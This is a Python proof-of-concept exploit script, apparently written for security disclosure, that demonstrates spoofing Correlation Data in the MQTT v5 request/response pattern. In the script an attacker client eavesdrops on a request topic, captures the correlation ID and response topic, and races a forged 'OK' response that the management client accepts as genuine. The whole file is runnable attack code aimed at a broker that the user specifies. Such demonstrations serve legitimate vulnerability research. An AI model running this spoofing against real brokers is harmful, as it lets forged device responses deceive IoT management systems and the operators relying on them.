#!/usr/bin/env python3
"""
PoC #16 — Correlation Data Spoofing in MQTT v5 Request/Response

Vulnerability:
  In MQTT v5's Request/Response pattern, Correlation Data links a
  request to its response. The broker forwards Correlation Data
  verbatim with no integrity protection. An attacker who can subscribe
  to the request topic sniffs the Correlation Data, then races to send
  a spoofed response with the same Correlation Data before the real
  device responds. The management system matches the Correlation Data
  and accepts the forged response as legitimate.

Usage:
  python poc.py --host <broker> --port 8883 --tls --username <u> --password <p>

Requirements:
  pip install paho-mqtt
"""

import argparse
import json
import ssl
import sys
import threading
import time
from datetime import datetime, timezone

try:
    import paho.mqtt.client as mqtt
    from paho.mqtt.enums import CallbackAPIVersion
    from paho.mqtt.properties import Properties
    from paho.mqtt.packettypes import PacketTypes
    CBV1 = CallbackAPIVersion.VERSION1
except ImportError:
    print("[ERROR] pip install paho-mqtt")
    sys.exit(1)

SEP = "=" * 70
REQUEST_TOPIC = "devices/sensor1/request"
RESPONSE_TOPIC = "devices/sensor1/response"
CORRELATION_ID = b"txn-9876-abcd"


def ts():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def log(msg):
    print(f"  [{ts()}] {msg}")


def banner(title):
    print(f"\n{SEP}\n  {title}\n{SEP}")


def make_client(args, client_id):
    c = mqtt.Client(CBV1, client_id=client_id, protocol=mqtt.MQTTv5)
    c._connect_timeout = 30
    if args.tls:
        if args.ca_cert or args.client_cert:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            if args.ca_cert:
                ctx.load_verify_locations(args.ca_cert)
            else:
                ctx.load_default_certs()
            if args.client_cert and args.client_key:
                ctx.load_cert_chain(args.client_cert, args.client_key)
            c.tls_set_context(ctx)
        else:
            c.tls_set()
    if args.username:
        c.username_pw_set(args.username, args.password)
    return c


def connect_wait(client, host, port):
    evt = threading.Event()
    client.on_connect = lambda *a: evt.set()
    client.connect(host, port, clean_start=True)
    client.loop_start()
    return evt.wait(timeout=10)


def main():
    parser = argparse.ArgumentParser(
        description="PoC #16 — Correlation Data Spoofing")
    parser.add_argument("--host", required=True)
    parser.add_argument("--port", type=int, default=1883)
    parser.add_argument("--tls", action="store_true")
    parser.add_argument("--username", default=None)
    parser.add_argument("--password", default=None)
    parser.add_argument("--ca-cert", default=None)
    parser.add_argument("--client-cert", default=None)
    parser.add_argument("--client-key", default=None)
    args = parser.parse_args()

    banner("PoC #16 — Correlation Data Spoofing")
    log(f"Target: {args.host}:{args.port}")

    # Phase 1: Attacker eavesdrops on request topic
    banner("Phase 1: Attacker eavesdrops on request topic")

    sniffed_cd = {}
    sniffed_rt = {}
    sniff_evt = threading.Event()

    def on_sniff(c, u, msg):
        if msg.properties:
            if hasattr(msg.properties, 'CorrelationData') and msg.properties.CorrelationData:
                sniffed_cd["val"] = msg.properties.CorrelationData
            if hasattr(msg.properties, 'ResponseTopic') and msg.properties.ResponseTopic:
                sniffed_rt["val"] = msg.properties.ResponseTopic
        sniff_evt.set()

    attacker = make_client(args, "attacker-sniff")
    attacker.on_message = on_sniff
    if not connect_wait(attacker, args.host, args.port):
        log("[ERROR] Attacker could not connect"); return 1
    attacker.subscribe(REQUEST_TOPIC, qos=1)
    time.sleep(1)
    log(f"Attacker subscribed to '{REQUEST_TOPIC}' (eavesdropping)")

    # Phase 2: Management system sends RPC request
    banner("Phase 2: Management system sends RPC request")

    mgmt = make_client(args, "mgmt-system")
    if not connect_wait(mgmt, args.host, args.port):
        log("[ERROR] Mgmt could not connect"); return 1

    req_props = Properties(PacketTypes.PUBLISH)
    req_props.ResponseTopic = RESPONSE_TOPIC
    req_props.CorrelationData = CORRELATION_ID

    request_payload = json.dumps({"command": "set-config", "threshold": 75})
    mgmt.publish(REQUEST_TOPIC, request_payload, qos=1, properties=req_props)
    log(f"Request sent: topic='{REQUEST_TOPIC}'")
    log(f"  CorrelationData: {CORRELATION_ID}")
    log(f"  ResponseTopic:   {RESPONSE_TOPIC}")

    sniff_evt.wait(timeout=10)

    cd_val = sniffed_cd.get("val")
    rt_val = sniffed_rt.get("val")
    if cd_val:
        cd_str = cd_val.decode('utf-8') if isinstance(cd_val, bytes) else str(cd_val)
        log(f"Attacker sniffed CorrelationData: {cd_str}")
        log(f"Attacker sniffed ResponseTopic:   {rt_val}")
    else:
        log("[FAIL] Attacker did not receive the request")
        attacker.loop_stop(); attacker.disconnect()
        mgmt.loop_stop(); mgmt.disconnect()
        return 1

    # Phase 3: Mgmt subscribes to response topic
    banner("Phase 3: Management system waits for response")

    mgmt_received = []
    mgmt_matched = {}
    mgmt_evt = threading.Event()

    def on_mgmt_msg(c, u, msg):
        entry = {"payload": msg.payload.decode()}
        if msg.properties and hasattr(msg.properties, 'CorrelationData'):
            entry["cd"] = msg.properties.CorrelationData
        mgmt_received.append(entry)
        if entry.get("cd") == CORRELATION_ID:
            mgmt_matched["first"] = entry
            mgmt_evt.set()

    mgmt.on_message = on_mgmt_msg
    mgmt.subscribe(RESPONSE_TOPIC, qos=1)
    time.sleep(1)
    log(f"Mgmt subscribed to '{RESPONSE_TOPIC}', waiting...")

    # Phase 4: Attacker sends spoofed response
    banner("Phase 4: Attacker sends spoofed response (races real device)")

    spoof_props = Properties(PacketTypes.PUBLISH)
    spoof_props.CorrelationData = cd_val

    spoof_payload = json.dumps({
        "result": "OK",
        "message": "threshold=75 applied (SPOOFED BY ATTACKER)"
    })
    attacker.publish(rt_val, spoof_payload, qos=1, properties=spoof_props)
    log(f"Spoofed response sent to '{rt_val}'")
    log(f"  CorrelationData: {cd_str}")
    log(f"  Payload: {spoof_payload}")

    mgmt_evt.wait(timeout=10)

    attacker.loop_stop(); attacker.disconnect()
    mgmt.loop_stop(); mgmt.disconnect()

    # Results
    banner("SUMMARY")

    if mgmt_matched.get("first"):
        entry = mgmt_matched["first"]
        matched_cd = entry.get("cd")
        matched_str = matched_cd.decode('utf-8') if isinstance(matched_cd, bytes) else str(matched_cd)
        log(f"Management system received response:")
        log(f"  Payload:         {entry['payload']}")
        log(f"  CorrelationData: {matched_str}")

        if matched_cd == CORRELATION_ID and "SPOOFED" in entry["payload"]:
            log("")
            log("[VULNERABILITY CONFIRMED]")
            log("")
            log("The management system accepted the attacker's spoofed response.")
            log("Correlation Data matched — the forged response was treated as legitimate.")
            log("")
            log("Attack chain:")
            log("  1. Attacker subscribes to request topic (eavesdropping)")
            log("  2. Mgmt sends request with CorrelationData + ResponseTopic")
            log("  3. Attacker sniffs CorrelationData from the request")
            log("  4. Attacker races to send spoofed response with same CorrelationData")
            log("  5. Mgmt matches CorrelationData → accepts forged response")
            return 0
        else:
            log("[PARTIAL] Response received but pattern mismatch")
            return 1
    else:
        log("[FAIL] No matching response received")
        return 1


if __name__ == "__main__":
    sys.exit(main())
